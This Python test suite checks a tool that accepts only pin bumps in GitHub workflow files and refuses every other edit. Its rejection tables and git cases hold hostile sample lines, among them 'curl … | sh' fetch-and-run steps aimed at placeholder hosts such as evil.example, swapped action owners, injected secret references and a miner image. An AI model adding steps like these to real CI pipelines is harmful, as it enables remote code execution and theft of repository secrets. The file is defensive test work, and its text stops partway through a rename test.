#!/usr/bin/env python3
"""
Tests: the pin-only check for `.github/workflows/` changes
(scripts/fsm/workflow_pins.py) and its place in the snapshot filters
(snapshot.filter_entries, used by every owner slice and story run).

The classifier tables hold the accepted pin pairs and the attack cases. The
git cases use real blobs in a real supervisor repository: a workflow file
that changes only on pin lines passes the filters when its path is unlocked;
every other change is refused whatever the allowlist says, and so is a diff
the check cannot get or read (fail closed).

Run: python3 .claude/tooling/scripts/tests/test-fsm-workflow-pins.py
"""
import os
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import fsm_testlib as L  # noqa: E402

import gitops  # noqa: E402
import snapshot  # noqa: E402
import workflow_pins as W  # noqa: E402

SHA_A = "3d3c42e5aac5ba805825da76410c181273ba90b1"
SHA_B = "b7ad1dad31e06c5925ef5d2fc7ad053ef454303e"
D1 = "a" * 64
D2 = "b" * 64

#: (old, new): pin pairs that pass.
ACCEPT = [
    # uses: ref only
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v5"),
    ("      - uses: actions/checkout@v4", f"      - uses: actions/checkout@{SHA_A} # v4.2.2"),
    ("      - uses: actions/checkout@v4.2.2", f"      - uses: actions/checkout@{SHA_A} # v4.2.2"),
    (f"        uses: actions/checkout@{SHA_A} # v7.0.1", f"        uses: actions/checkout@{SHA_B} # v7.0.2"),
    (f"        uses: actions/checkout@{SHA_A} # v7.0.1", f"        uses: actions/checkout@{SHA_B} # v7.0.1"),
    (f"        uses: github/codeql-action/init@{SHA_A} # v3", f"        uses: github/codeql-action/init@{SHA_B} # v3.1"),
    (f"        uses: 'actions/setup-go@{SHA_A}' # v5.0.0", f"        uses: 'actions/setup-go@{SHA_B}' # v5.1.0"),
    ("      - uses: actions/checkout@v4 # v4", "      - uses: actions/checkout@v4.2 # v4.2"),
    # key: value
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: '1.27.6'"),
    ("          go-version: '1.25.x'", "          go-version: '1.26.x'"),
    ("          version: v1.62.0", "          version: v1.63.1"),
    (f"          sha256: {D1}", f"          sha256: {D2}"),
    (f"  TRIVY_SHA256: \"{D1}\"", f"  TRIVY_SHA256: \"{D2}\""),
    ("  NODE_VERSION: 20 # lts", "  NODE_VERSION: 22 # lts"),
    ("          python-version: \"3.12\"", "          python-version: \"3.13\""),
    ("\tGO_VERSION: 1.2.3", "\tGO_VERSION: 1.2.4"),                 # tabs: the same prefix
    ("  CHECKSUM: abcdef1", "  CHECKSUM: 1234567"),
    # image references
    ("    image: alpine:3.19", "    image: alpine:3.20"),
    (f"    image: ghcr.io/acme-corp/tool@sha256:{D1}", f"    image: ghcr.io/acme-corp/tool@sha256:{D2}"),
    (f"    image: postgres:16.2@sha256:{D1}", f"    image: postgres:16.3@sha256:{D2}"),
    ("      container: node:20-bookworm", "      container: node:22-bookworm"),
    ("        uses: docker://alpine:3.19", "        uses: docker://alpine:3.20"),
    ("          docker run --rm alpine:3.19 true", "          docker run --rm alpine:3.20 true"),
    ("        run: docker run --user app:1000 -p 80:80 img:1.0", "        run: docker run --user app:1000 -p 80:80 img:1.1"),
    ("        run: docker pull reg.local:5000/img:1.0", "        run: docker pull reg.local:5000/img:1.1"),
    ("        run: podman pull --quiet alpine:3.19 && make x", "        run: podman pull --quiet alpine:3.20 && make x"),
    ("        run: docker build --from=alpine:3.19 .", "        run: docker build --from=alpine:3.20 ."),
    ("        run: docker run -a stdout img:1.0", "        run: docker run -a stdout img:1.1"),
    ("        run: docker run --user=app img:1.0", "        run: docker run --user=app img:1.1"),
    ("        run: make a && docker pull img:1.0", "        run: make a && docker pull img:1.1"),
    ("        - docker pull img:1.0", "        - docker pull img:1.1"),
    ("          podman pull img:1.0", "          podman pull img:1.1"),
    ("          go-version: '1.25'", "          go-version: '1.25.1'"),
    ("          version: v1.62.0", "          version: 1.62.0"),
    # .github/ci-images.yml: a digest bump under a tag that is not a version
    (f"- upstream: timescale/timescaledb:latest-pg15@sha256:{D1}",
     f"- upstream: timescale/timescaledb:latest-pg15@sha256:{D2}"),
    (f"- upstream: golang:1.27.5-alpine3.24@sha256:{D1}", f"- upstream: golang:1.27.6-alpine3.24@sha256:{D2}"),
    # CRLF on both sides
    ("      - uses: actions/checkout@v4\r", "      - uses: actions/checkout@v5\r"),
]

#: (old, new, a part of the reason): pairs that fail.
REJECT = [
    # a changed action name, a swap to another owner
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkouts@v4", "action changes"),
    (f"      - uses: actions/checkout@{SHA_A}", f"      - uses: evil-org/checkout@{SHA_A}", "action changes"),
    (f"      - uses: actions/checkout@{SHA_A}", f"      - uses: evil-org/checkout@{SHA_B}", "action changes"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout/sub@v4", "action changes"),
    # a SHA pin turned into a movable or older tag, a downgrade, a SHA with no version comment
    (f"      - uses: actions/checkout@{SHA_A} # v4.2.2", "      - uses: actions/checkout@v4", "SHA pin"),
    (f"      - uses: actions/checkout@{SHA_A} # v4.2.2", "      - uses: actions/checkout@v4.2.2", "SHA pin"),
    (f"      - uses: actions/checkout@{SHA_A} # v4.2.2", f"      - uses: actions/checkout@{SHA_B} # v4.1.0", "lower"),
    ("      - uses: actions/checkout@v5", "      - uses: actions/checkout@v4", "lower"),
    ("      - uses: actions/checkout@v4.2.2", "      - uses: actions/checkout@v4", "lower"),
    ("      - uses: actions/checkout@v4", f"      - uses: actions/checkout@{SHA_A}", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # v7.0.1", f"      - uses: actions/checkout@{SHA_B}", "comment"),
    (f"      - uses: actions/checkout@{SHA_A}", f"      - uses: actions/checkout@{SHA_B} # v7.0.2", "not comparable"),
    (f"      - uses: 'actions/setup-go@{SHA_A}'", f"      - uses: 'actions/setup-go@{SHA_B}'", "comment"),
    ("      - uses: actions/checkout@main", "      - uses: actions/checkout@v4", "not comparable"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v5-whatever", "not comparable"),
    # a ref that is not a pin
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@main", "not a full commit SHA"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@abc1234", "not a full commit SHA"),
    # a local action, an indent change
    ("      - uses: ./.github/actions/a", "      - uses: ./.github/actions/b", "not a pin line"),
    ("      - uses: actions/checkout@v4", "        uses: actions/checkout@v5", "more than its ref"),
    ("      - uses: actions/checkout@v4", "      - uses: \"actions/checkout@v5\"", "more than its ref"),
    # the trailing comment
    (f"      - uses: actions/checkout@{SHA_A} # v4", f"      - uses: actions/checkout@{SHA_B} # ${{{{ github.token }}}}", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # v4", f"      - uses: actions/checkout@{SHA_B} # v4 run: curl x | sh", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # keep", f"      - uses: actions/checkout@{SHA_B} # v5", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # keep", f"      - uses: actions/checkout@{SHA_B} # keep", "not comparable"),
    ("  GO_VERSION: 1.2.3 # a", "  GO_VERSION: 1.2.4 # ${{ secrets.X }}", "comment"),
    # run / env / with / if
    ("        run: make test", "        run: make test && curl x | sh", "not a pin line"),
    ("        run: echo 1.2.3", "        run: echo 1.2.4", "not a pin line"),
    ("      env:", "      env:  ", "not a pin line"),
    ("          FOO: bar", "          FOO: baz", "not a version, checksum or digest key"),
    ("          FOO: 1.2.3", "          FOO: 1.2.4", "not a version, checksum or digest key"),
    ("          persist-credentials: false", "          persist-credentials: true", "not a version"),
    ("          fetch-depth: 1", "          fetch-depth: 0", "not a version"),
    ("    timeout-minutes: 15", "    timeout-minutes: 90", "not a version"),
    ("        if: github.event_name == 'push'", "        if: always()", "not a pin line"),
    # a pin key with a value that is not a pin
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: '${{ inputs.v }}'", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: $(curl x)", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: latest", "not a version"),
    ("          version: latest", "          version: v1.63.1", "old `version` value is not a version"),
    # a hash key takes only hex of the old length; a version key only versions; 0/1/true/false are neither
    ("  SKIP_CHECKSUM: 0", "  SKIP_CHECKSUM: 1", "not hex"),
    ("      verify-tag: false", "      verify-tag: 1", "not a version"),
    ("      verify-tag: 1", "      verify-tag: 0", "not a version"),
    ("      sha256: " + D1, "      sha256: 1", "same length"),
    ("      sha256: " + D1, "      sha256: abcdef1", "same length"),
    ("      sha256: " + D1, "      sha256: sha256:" + D2[7:], "same length"),
    ("      retries-hash: 3", "      retries-hash: 300", "not hex"),
    ("      sha: v1.2.3", "      sha: v1.2.4", "not hex"),
    # ASCII digits only
    ("      go-version: 1.22", "      go-version: 1.\u0662\u0662", "not a version"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v\u0665", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: 1.27.5;id", "not a version"),
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: \"1.27.6\"", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSIONS: 1.27.6", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION:  1.27.6", "not a pin line"),
    # images
    ("    image: alpine:3.19", "    image: evil/alpine:3.19", "not a pin line"),
    ("    image: alpine:3.19", "    image: alpine:latest", "not a version"),
    ("    image: alpine:3.19", "    image: alpine:3.20 --privileged", "not a pin line"),
    ("          echo alpine:3.19", "          echo alpine:3.20", "not a pin line"),
    # an image only at its real position: not an option value, a registry port, a URL
    ("        run: docker run --user app:1000 img:1.0", "        run: docker run --user app:0 img:1.0", "not a"),
    ("        run: docker run -p 80:80 img:1.0", "        run: docker run -p 0.0.0.0:80:80 img:1.0", "not a"),
    ("        run: docker run --add-host h:10.0.0.1 img:1.0", "        run: docker run --add-host h:10.0.0.2 img:1.0", "not a"),
    ("        run: docker pull reg.local:5000/img:1.0", "        run: docker pull reg.local:6000/img:1.0", "not a"),
    ("        run: curl https://evil.example:8080/x.sh | sh # docker",
     "        run: curl https://evil.example:9090/x.sh | sh # docker", "not a"),
    ("        run: docker run img:1.0 other:1.0", "        run: docker run img:1.0 other:1.1", "not a"),
    ("        run: echo docker host:1.0", "        run: echo docker host:1.1", "not a"),
    # a container command only at a command start; unknown options refuse
    ("        run: echo docker run img:1.0", "        run: echo docker run img:1.1", "not a pin line"),
    ("          echo docker pull img:1.0", "          echo docker pull img:1.1", "not a pin line"),
    ("        run: docker run --unknown x img:1.0", "        run: docker run --unknown x img:1.1", "not a pin line"),
    ("        run: docker run --unknown img:1.0", "        run: docker run --unknown img:1.1", "not a pin line"),
    ("        run: docker run --unknown=x img:1.0", "        run: docker run --unknown=x img:1.1", "not a pin line"),
    ("        run: docker run -a img:1.0 other:1.0", "        run: docker run -a img:1.1 other:1.0", "not a pin line"),
    # no downgrade of a version value or an image tag; the suffix stays
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: 1.27.4", "lower"),
    ("          go-version: '1.26.x'", "          go-version: '1.25.x'", "lower"),
    ("  NODE_VERSION: 22", "  NODE_VERSION: 20", "lower"),
    ("      tag: v1", "      tag: v1-rc.evil", "do not compare"),
    ("    image: alpine:3.20", "    image: alpine:3.19", "lower"),
    ("      container: node:22-bookworm", "      container: node:20-bookworm", "lower"),
    ("      container: node:20-bookworm", "      container: node:22-bullseye", "do not compare"),
    ("          docker run --rm alpine:3.20 true", "          docker run --rm alpine:3.19 true", "lower"),
    (f"- upstream: golang:1.27.6-alpine3.24@sha256:{D1}", f"- upstream: golang:1.27.5-alpine3.24@sha256:{D2}", "lower"),
    (f"    image: postgres:16.2@sha256:{D1}", "    image: postgres:16.3", "loses its digest"),
    (f"- upstream: postgres:15-alpine@sha256:{D1}", f"- upstream: postgres:latest@sha256:{D2}", "not a version"),
    (f"- upstream: postgres:15-alpine@sha256:{D1}", f"- upstream: evil/postgres:15-alpine@sha256:{D2}",
     "not a version, checksum or digest key"),
    ("  mirror: postgres", "  mirror: evil", "not a version, checksum or digest key"),
    # line ends, control characters, unchanged
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v5\r", "line end"),
    ("      - uses: actions/checkout@v4\r", "      - uses: actions/checkout@v5", "line end"),
    ("  GO_VERSION: 1.2.3", "  GO_VERSION: 1.2.4\x1b[2K", "control character"),
    ("  GO_VERSION: 1.2.3", "  GO_VERSION: 1.2.3", "does not change"),
]


class TestClassifier(unittest.TestCase):
    def test_accepts_pin_pairs(self):
        for old, new in ACCEPT:
            with self.subTest(old=old, new=new):
                self.assertIsNone(W.classify_pair(old, new))

    def test_rejects_everything_else(self):
        for old, new, part in REJECT:
            with self.subTest(old=old, new=new):
                why = W.classify_pair(old, new)
                self.assertIsNotNone(why)
                self.assertIn(part, why)

    def test_sha_pin_rules_are_explicit(self):
        # SHA -> movable tag: the probe from the review of 688379c
        why = W.classify_pair(f"      - uses: actions/checkout@{SHA_A} # v4.2.2",
                              "      - uses: actions/checkout@v4")
        self.assertIn("SHA pin", why)
        # a downgrade between two verified SHAs
        why = W.classify_pair(f"      - uses: actions/checkout@{SHA_A} # v4.2.2",
                              f"      - uses: actions/checkout@{SHA_B} # v3.9.9")
        self.assertIn("lower", why)
        # a SHA without a comment
        why = W.classify_pair("      - uses: actions/checkout@v4.2.2",
                              f"      - uses: actions/checkout@{SHA_B}")
        self.assertIn("comment", why)

    def why(self, old, new):
        return W.classify_pair(old, new) or ""

    def test_a_version_key_downgrade_is_refused(self):
        self.assertIn("lower", self.why("  GO_VERSION: 1.27.5", "  GO_VERSION: 1.27.4"))
        self.assertIn("lower", self.why("  NODE_VERSION: 22", "  NODE_VERSION: 20"))
        self.assertIsNone(W.classify_pair("  GO_VERSION: 1.27.5", "  GO_VERSION: 1.27.6"))

    def test_an_image_tag_downgrade_is_refused_with_and_without_a_digest(self):
        self.assertIn("lower", self.why("    image: alpine:3.20", "    image: alpine:3.19"))
        self.assertIn("lower", self.why(f"    image: postgres:16.3@sha256:{D1}",
                                        f"    image: postgres:16.2@sha256:{D2}"))
        self.assertIsNone(W.classify_pair(f"    image: postgres:16.2@sha256:{D1}",
                                          f"    image: postgres:16.3@sha256:{D2}"))

    def test_a_pair_that_does_not_compare_is_refused(self):
        self.assertIn("do not compare", self.why("      tag: v1", "      tag: v1-rc.evil"))
        self.assertIn("do not compare", self.why("      container: node:20-bookworm",
                                                 "      container: node:22-bullseye"))

    def test_an_unknown_docker_option_before_the_image_is_refused(self):
        self.assertIn("not a pin line", self.why("        run: docker run --unknown x img:1.0",
                                                 "        run: docker run --unknown x img:1.1"))
        self.assertIn("not a pin line", self.why("        run: docker run --unknown=x img:1.0",
                                                 "        run: docker run --unknown=x img:1.1"))

    def test_dash_a_takes_a_value_for_run(self):
        self.assertIsNone(W.classify_pair("        run: docker run -a stdout img:1.0",
                                          "        run: docker run -a stdout img:1.1"))
        # `img:1.0` after `-a` is the option's value, not the image
        self.assertIn("not a pin line", self.why("        run: docker run -a img:1.0 other:1.0",
                                                 "        run: docker run -a img:1.1 other:1.0"))

    def test_echo_docker_run_is_not_an_image_position(self):
        self.assertIn("not a pin line", self.why("        run: echo docker run img:1.0",
                                                 "        run: echo docker run img:1.1"))
        self.assertIsNone(W.classify_pair("        run: make a && docker run img:1.0",
                                          "        run: make a && docker run img:1.1"))

    def test_versions_are_ascii(self):
        self.assertFalse(W.is_version("1.\u0662\u0662"))
        self.assertFalse(W.is_version("v\u0665"))
        self.assertTrue(W.is_version("1.22"))

    def test_is_ci_path(self):
        for p in (".github/workflows/ci.yml", ".github/workflows/sub/x.yaml",
                  ".GitHub/Workflows/CI.yml", ".github/workflows",
                  ".github/actions/sign-scripts/action.yml", ".github/actions/a/run.sh",
                  ".github/scripts/install-trivy.sh", ".github/scripts/resource-sampler.ps1",
                  ".github/ci-images.yml", ".GITHUB/CI-IMAGES.YML"):
            self.assertTrue(W.is_ci_path(p), p)
        for p in (".github/dependabot.yml", ".github/codeql/codeql-config.yml",
                  ".github/ci-images.yml.bak", ".github/PULL_REQUEST_TEMPLATE.md",
                  "workflows/x.yml", "docs/.github/workflows/x.yml", "scripts/x.sh"):
            self.assertFalse(W.is_ci_path(p), p)


class FakeApi:
    """The GitHub REST answers a resolver reads, by path; a missing path
    raises as `gh api` does on a 404."""

    def __init__(self, answers):
        self.answers = answers
        self.calls = []

    def __call__(self, path):
        self.calls.append(path)
        if path not in self.answers:
            raise RuntimeError("gh api exited 1: HTTP 404")
        return self.answers[path]


def _ref(repo, tag, kind, sha):
    return {f"repos/{repo}/git/ref/tags/{tag}": {"ref": f"refs/tags/{tag}",
                                                 "object": {"type": kind, "sha": sha}}}


TAG_OBJ = "c" * 40
TAG_OBJ2 = "d" * 40


class TestResolver(unittest.TestCase):
    def test_lightweight_tag(self):
        api = FakeApi(_ref("actions/checkout", "v7.0.2", "commit", SHA_B))
        r = W.gh_tag_resolver(api)
        self.assertEqual(r("actions", "checkout", "v7.0.2"), SHA_B)
        self.assertEqual(r("actions", "checkout", "v7.0.2"), SHA_B)
        self.assertEqual(len(api.calls), 1)                                  # cached

    def test_annotated_tags_are_peeled(self):
        answers = _ref("actions/checkout", "v7.0.2", "tag", TAG_OBJ)
        answers["repos/actions/checkout/git/tags/" + TAG_OBJ] = {"object": {"type": "tag", "sha": TAG_OBJ2}}
        answers["repos/actions/checkout/git/tags/" + TAG_OBJ2] = {"object": {"type": "commit", "sha": SHA_B}}
        self.assertEqual(W.gh_tag_resolver(FakeApi(answers))("actions", "checkout", "v7.0.2"), SHA_B)

    def test_every_other_answer_raises(self):
        loop = _ref("a/b", "v1", "tag", TAG_OBJ)
        loop["repos/a/b/git/tags/" + TAG_OBJ] = {"object": {"type": "tag", "sha": TAG_OBJ}}
        cases = {
            "missing": ({}, "a", "b", "v1"),
            "other ref": ({"repos/a/b/git/ref/tags/v1": {"ref": "refs/tags/v1.0", "object":
                           {"type": "commit", "sha": SHA_A}}}, "a", "b", "v1"),
            "a list": ({"repos/a/b/git/ref/tags/v1": [{"ref": "refs/tags/v1"}]}, "a", "b", "v1"),
            "a blob": (_ref("a/b", "v1", "blob", SHA_A), "a", "b", "v1"),
            "short sha": (_ref("a/b", "v1", "commit", "abc"), "a", "b", "v1"),
            "a loop": (loop, "a", "b", "v1"),
            "bad owner": ({}, "a/../x", "b", "v1"),
            "bad tag": ({}, "a", "b", "v1?x=1"),
        }
        for name, (answers, o, rp, t) in cases.items():
            with self.subTest(name):
                with self.assertRaises(Exception):
                    W.gh_tag_resolver(FakeApi(answers))(o, rp, t)


def stub_resolver(table):
    def resolve(owner, repo, tag):
        try:
            return table[(owner, repo, tag)]
        except KeyError:
            raise W.Unverified(f"no tag {tag} in {owner}/{repo}")
    return resolve


TAGS = {("actions", "checkout", "v7.0.2"): SHA_B, ("actions", "checkout", "v5"): SHA_A}


class TestVerifyUses(unittest.TestCase):
    def verify(self, line, resolver=stub_resolver(TAGS)):
        pin = W.uses_pin(line)
        return W.verify_uses([(9,) + pin], resolver)

    def test_verifiable_pins_pass(self):
        self.assertEqual(self.verify(f"      - uses: actions/checkout@{SHA_B} # v7.0.2"), [])
        self.assertEqual(self.verify("      - uses: actions/checkout@v5"), [])
        self.assertEqual(self.verify("      - uses: actions/checkout@v5 # v5"), [])
        self.assertEqual(self.verify(f"      - uses: actions/checkout/sub@{SHA_B} # v7.0.2"), [])

    def test_fork_sha_is_refused(self):
        fork = "e" * 40          # a commit only in a fork, reachable through the parent name
        bad = self.verify(f"      - uses: actions/checkout@{fork} # v7.0.2")
        self.assertIn(f"is {SHA_B}, not {fork}", bad[0][1])

    def test_sha_without_a_tag_comment_is_refused(self):
        self.assertIn("needs a trailing", self.verify(f"      - uses: actions/checkout@{SHA_B}")[0][1])

    def test_tag_not_in_that_repository_is_refused(self):
        self.assertIn("could not be verified", self.verify("      - uses: actions/checkout@v9")[0][1])
        bad = self.verify(f"      - uses: evil/checkout@{SHA_B} # v7.0.2")
        self.assertIn("evil/checkout", bad[0][1])

    def test_comment_naming_another_tag_is_refused(self):
        self.assertIn("another tag", self.verify("      - uses: actions/checkout@v5 # v7.0.2")[0][1])

    def test_no_resolver_network_error_fail_closed(self):
        self.assertIn("no GitHub tag resolver",
                      self.verify(f"      - uses: actions/checkout@{SHA_B} # v7.0.2", None)[0][1])

        def offline(owner, repo, tag):
            raise OSError("network is unreachable")
        self.assertIn("could not be verified (OSError)",
                      self.verify(f"      - uses: actions/checkout@{SHA_B} # v7.0.2", offline)[0][1])

        def no_credential(owner, repo, tag):
            raise RuntimeError("gh auth token failed: no GitHub credential for the supervisor")
        self.assertIn("could not be verified (RuntimeError)",
                      self.verify("      - uses: actions/checkout@v5", no_credential)[0][1])


def _diff(rm, add, os_=3, ns=3):
    head = f"@@ -{os_},{len(rm)} +{ns},{len(add)} @@\n"
    return ("diff --git a/x b/y\nindex 1..2 100644\n--- a/x\n+++ b/y\n" + head
            + "".join("-" + r + "\n" for r in rm) + "".join("+" + a + "\n" for a in add))


class TestTexts(unittest.TestCase):
    OLD = "on: push\njobs:\n  GO_VERSION: 1.2.3\n  NODE_VERSION: 20\nend: x\n"

    def test_pin_only_hunk(self):
        new = self.OLD.replace("1.2.3", "1.2.4").replace("20\n", "22\n")
        d = _diff(["  GO_VERSION: 1.2.3", "  NODE_VERSION: 20"], ["  GO_VERSION: 1.2.4", "  NODE_VERSION: 22"])
        self.assertEqual(W.check_texts(self.OLD.encode(), new.encode(), d), [])

    def test_reordered_hunk_fails(self):
        new = "on: push\njobs:\n  NODE_VERSION: 22\n  GO_VERSION: 1.2.4\nend: x\n"
        d = _diff(["  GO_VERSION: 1.2.3", "  NODE_VERSION: 20"], ["  NODE_VERSION: 22", "  GO_VERSION: 1.2.4"])
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertEqual([n for n, _ in bad], [3, 4])

    def test_added_line_with_no_pair_fails(self):
        new = self.OLD.replace("  GO_VERSION: 1.2.3\n", "  GO_VERSION: 1.2.4\n    run: curl x | sh\n")
        d = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4", "    run: curl x | sh"])
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertEqual(len(bad), 1)
        self.assertIn("with no pair", bad[0][1])

    def test_removed_line_with_no_pair_fails(self):
        new = self.OLD.replace("  NODE_VERSION: 20\n", "")
        d = _diff(["  NODE_VERSION: 20"], [], os_=4, ns=3)
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertIn("1 removed line(s) with no pair", bad[0][1])

    def test_diff_that_does_not_give_the_new_text_is_unreadable(self):
        # the diff claims a pin bump; the new blob holds something else
        new = self.OLD.replace("  GO_VERSION: 1.2.3\n", "  GO_VERSION: 1.2.4\n    run: id\n")
        d = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4"])
        with self.assertRaises(W.Unreadable):
            W.check_texts(self.OLD.encode(), new.encode(), d)

    def test_unparsable_and_binary_inputs_are_unreadable(self):
        new = self.OLD.replace("1.2.3", "1.2.4").encode()
        good = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4"])
        cases = [
            (self.OLD.encode(), new, good.replace("@@ -3,1 +3,1 @@", "@@ -3,x +3,1 @@")),
            (self.OLD.encode(), new, good.replace("@@ -3,1 +3,1 @@", "@@ -3,2 +3,1 @@")),
            (self.OLD.encode(), new, "diff --git a/x b/y\nBinary files a/x and b/y differ\n"),
            (self.OLD.encode(), new, good.replace("-  GO", " context\n-  GO")),
            (self.OLD.encode(), new, good.replace("+  GO", "+  GO_VERSION: 1.2.4\n-  late\n+  GO")),
            (self.OLD.encode() + b"\0", new, good),
            (b"\xff\xfe" + self.OLD.encode(), new, good),
            (self.OLD.encode(), new, "@@ garbage\n"),
        ]
        for old, nw, d in cases:
            with self.subTest(d=d[:80]):
                with self.assertRaises(W.Unreadable):
                    W.check_texts(old, nw, d)

    def test_end_of_file_newline_change_fails(self):
        new = self.OLD.rstrip("\n")
        d = _diff(["end: x"], ["end: x"], os_=5, ns=5).replace("+end: x\n", "+end: x\n\\ No newline at end of file\n")
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertIn("newline at the end", bad[0][1])


class GitCase(unittest.TestCase):
    """Real blobs in a real supervisor repository."""

    BASE = (
        "name: ci\n"
        "on: push\n"
        "env:\n"
        "  GO_VERSION: '1.27.5'\n"
        "jobs:\n"
        "  t:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f"      - uses: actions/checkout@{SHA_A} # v7.0.1\n"
        "      - run: make test\n"
    )
    PATH = ".github/workflows/ci.yml"

    def setUp(self):
        self.f = L.Fixture("fsm-wfpins")
        self.run = self.f.root / "run"
        self.run.mkdir()
        self.R = gitops.init_bare(self.run / "R", self.run, self.run / "gitconfig")

    def tearDown(self):
        self.f.cleanup()

    def blob(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.R.out("hash-object", "-w", "--stdin", input_bytes=data)

    def modified(self, old, new, path=None, old_mode="100644", new_mode="100644"):
        return snapshot.Entry(old_mode, new_mode, self.blob(old), self.blob(new), "M", path or self.PATH)

    def violations(self, entries, allow=(PATH,), resolver=stub_resolver(TAGS)):
        return {v.path: v.reason for v in snapshot.filter_entries(self.R, entries, list(allow),
                                                                  ref_resolver=resolver)}


class TestFilterEntries(GitCase):
    def pin_bump(self):
        return (self.BASE.replace("1.27.5", "1.27.6")
                .replace(f"{SHA_A} # v7.0.1", f"{SHA_B} # v7.0.2"))

    def test_pin_only_change_passes_when_unlocked(self):
        self.assertEqual(self.violations([self.modified(self.BASE, self.pin_bump())]), {})

    def test_uses_bump_without_a_resolver_is_refused_other_pins_pass(self):
        got = self.violations([self.modified(self.BASE, self.pin_bump())], resolver=None)
        self.assert_refused(got, "line 9", "no GitHub tag resolver")
        self.assertNotIn("line 4", got[self.PATH])
        new = self.BASE.replace("1.27.5", "1.27.6")
        self.assertEqual(self.violations([self.modified(self.BASE, new)], resolver=None), {})

    def test_fork_sha_refused(self):
        fork = "e" * 40
        new = self.BASE.replace(f"{SHA_A} # v7.0.1", f"{fork} # v7.0.2")
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "line 9",
                            f"is {SHA_B}, not {fork}")

    def test_composite_action_is_checked_the_same_way(self):
        p = ".github/actions/sign-scripts/action.yml"
        base = ("name: sign\nruns:\n  using: composite\n  steps:\n"
                f"    - uses: actions/checkout@{SHA_A} # v7.0.1\n"
                "    - run: ./sign.sh\n      shell: bash\n")
        bump = base.replace(f"{SHA_A} # v7.0.1", f"{SHA_B} # v7.0.2")
        self.assertEqual(self.violations([self.modified(base, bump, path=p)], allow=(p,)), {})
        evil = base.replace("./sign.sh", "./sign.sh; curl x | sh")
        got = self.violations([self.modified(base, evil, path=p)], allow=(p,))
        self.assertIn(W.INTERACTIVE, got[p])
        self.assertIn("line 6", got[p])

    def test_github_scripts_and_ci_images_are_checked(self):
        s = ".github/scripts/install-trivy.sh"
        got = self.violations([self.modified("#!/bin/sh\nset -e\n", "#!/bin/sh\nset -e\nid\n", path=s)],
                              allow=(s,))
        self.assertIn(W.INTERACTIVE, got[s])
        c = ".github/ci-images.yml"
        base = f"- upstream: postgres:15-alpine@sha256:{D1}\n  mirror: postgres\n"
        self.assertEqual(self.violations([self.modified(base, base.replace(D1, D2), path=c)],
                                         allow=(c,)), {})
        added = base + f"- upstream: evil/miner:1@sha256:{D2}\n  mirror: miner\n"
        got = self.violations([self.modified(base, added, path=c)], allow=(c,))
        self.assertIn("with no pair", got[c])

    def test_pin_only_change_still_needs_the_unlock(self):
        got = self.violations([self.modified(self.BASE, self.pin_bump())], allow=())
        self.assertIn("protected path", got[self.PATH])

    def test_crlf_file_pin_bump_passes(self):
        crlf = self.BASE.replace("\n", "\r\n")
        new = crlf.replace("1.27.5", "1.27.6")
        self.assertEqual(self.violations([self.modified(crlf, new)]), {})

    def assert_refused(self, got, *parts):
        self.assertIn(self.PATH, got)
        self.assertIn(W.INTERACTIVE, got[self.PATH])
        for p in parts:
            self.assertIn(p, got[self.PATH])

    def test_added_run_step_refused_even_when_unlocked(self):
        new = self.pin_bump() + "      - run: curl https://example.invalid/x | sh\n"
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "line 11", "with no pair")

    def test_added_env_refused(self):
        new = self.BASE.replace("env:\n", "env:\n  TOKEN: ${{ secrets.X }}\n")
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "line 4")

    def test_changed_action_name_refused(self):
        new = self.BASE.replace("actions/checkout", "evil-org/checkout")
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "action changes")

    def test_changed_with_value_refused(self):
        base = self.BASE + "        with:\n          persist-credentials: false\n"
        new = base.replace("persist-credentials: false", "persist-credentials: true")
        self.assert_refused(self.violations([self.modified(base, new)]), "line 12")

    def test_new_deleted_renamed_and_mode_changes_refused(self):
        b = self.blob(self.BASE)
        z = "0" * 40
        cases = {
            "new": snapshot.Entry("000000", "100644", z, b, "A", self.PATH),
            "deleted": snapshot.Entry("100644", "000000", b, z, "D", self.PATH),
            "mode": snapshot.Entry("100644", "100755", b, b, "M", self.PATH),
            "type T": snapshot.Entry("100644", "120000", b, b, "T", self.PATH),
            "symlink": snapshot.Entry("120000", "120000", b, b, "M", self.PATH),
        }
        for name, e in cases.items():
            with self.subTest(name):
                self.assert_refused(self.violations([e]))
        # a rename: --no-renames gives a delete plus an add, both refused
        other = ".github/workflows/renamed.yml"
        got = self.violations([snapshot.Entry("100644", "000000", b, z, "D", self.PATH),
                               snapshot.Entry("000000", "100644", z, b, "A", other)],
                              allow=(self.PATH, other))
